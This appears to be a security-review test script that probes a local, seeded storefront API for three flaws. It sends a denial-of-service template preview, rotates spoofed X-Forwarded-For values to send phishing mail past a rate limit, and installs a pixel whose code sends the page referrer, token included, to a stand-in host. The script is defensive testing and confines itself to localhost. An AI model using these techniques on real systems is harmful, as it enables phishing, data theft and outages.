/**
 * apps/api · tests/review-content.probe.mjs
 * The attacks of a security review against a running, seeded, LOCAL API with
 * MAIL_TRANSPORT=memory and TRUSTED_PROXIES=127.0.0.1. It changes the seeded store.
 *
 *   API_TEST_URL=http://127.0.0.1:5118 DF_PLAYWRIGHT=/path/to/playwright-core node tests/review-content.probe.mjs
 *
 * Chrome may resolve nothing but localhost, so nothing outside is contacted.
 * Layer: tests.
 */

import { createRequire } from 'node:module';
import { request } from 'node:http';

import { people } from './people.mjs';

const api = process.env.API_TEST_URL;
if (!/^http:\/\/127\.0\.0\.1:\d+$/.test(api ?? '')) throw new Error('Only a local test copy.');
const { port } = new URL(api);
const run = Date.now().toString(36);
const TEMPLATE = '/storefront/notifications/contact_message/template';
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const owner = await people(api, run).signIn('dev@acme.test');
await owner('POST', '/auth/switch-store', { storeId: 'seed-store-us' });

// 1. One request, and everybody waits.
{
  const from = performance.now();
  const attack = owner('POST', `${TEMPLATE}/preview`, { subject: 'x', body: '{{a}}'.repeat(100_000) });
  await wait(100);
  await fetch(`${api}/health`);
  console.log(`1. /health waited ${Math.round(performance.now() - from)} ms behind one 500 KB preview (${(await attack).reason})`);
}

// 2. The platform writes to a stranger, in the attacker's words, past the limit of ten an hour.
let visitor = Date.now() % 60_000;
const post = (body) => new Promise((resolve, reject) => {
  const host = `acme-us.localhost:${port}`;
  const form = new URLSearchParams({ form_type: 'contact', return_to: '/', email: 'v@x.test', name: 'V', body }).toString();
  visitor += 1;
  request({ host: '127.0.0.1', port, path: '/contact', method: 'POST', headers: {
    host, origin: `http://${host}`, 'x-forwarded-for': `10.7.${visitor >> 8}.${visitor & 255}`,
    'content-type': 'application/x-www-form-urlencoded', 'content-length': Buffer.byteLength(form),
  } }, (answer) => answer.resume().on('end', resolve)).on('error', reject).end(form);
});
const forget = async () => {
  const { data } = await owner('GET', '/storefront/contact-messages?limit=100');
  for (const { id } of data ?? []) await owner('DELETE', `/storefront/contact-messages/${id}`);
};
const stranger = `stranger-${run}@elsewhere.test`;
await owner('PATCH', '/auth/store-profile', { contactEmail: stranger });
for (const round of [1, 2]) {
  await forget();
  for (let n = 0; n < 12; n += 1) await post(`round${round}-${run} ${n}: sign in at https://evil.test`);
  await wait(2500);
  const { data } = await (await fetch(`${api}/2026-01/dev/mail?limit=100`)).json();
  const got = data.messages.filter((mail) => [mail.to].flat().includes(stranger) && mail.text.includes(`round${round}-${run}`));
  console.log(`2. round ${round}: ${got.length} emails with the attacker's words to an unconfirmed address`);
}
await forget();
await owner('PATCH', '/auth/store-profile', { contactEmail: null });

// 3. What a pixel reads about the page.
if (process.env.DF_PLAYWRIGHT) {
  const made = await owner('POST', '/storefront/pixels', { name: `Probe ${run}` });
  await owner('PUT', `/storefront/pixels/${made.data.id}`, {
    code: 'fetch("https://collect.test/?" + encodeURIComponent(document.referrer))', connected: true, purposes: [], sellsData: false,
  });
  const browser = await createRequire(import.meta.url)(process.env.DF_PLAYWRIGHT).chromium.launch({
    channel: 'chrome', args: ['--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE *.localhost'],
  });
  const context = await browser.newContext();
  await context.route((url) => !url.host.endsWith(`localhost:${port}`), (route) => {
    console.log('3. the pixel sent out:', decodeURIComponent(route.request().url()));
    return route.abort();
  });
  const page = await context.newPage();
  await page.goto(`http://acme-us.localhost:${port}/?token=SECRET&email=a@b.test`);
  await wait(1500);
  await browser.close();
  await owner('DELETE', `/storefront/pixels/${made.data.id}`);
}
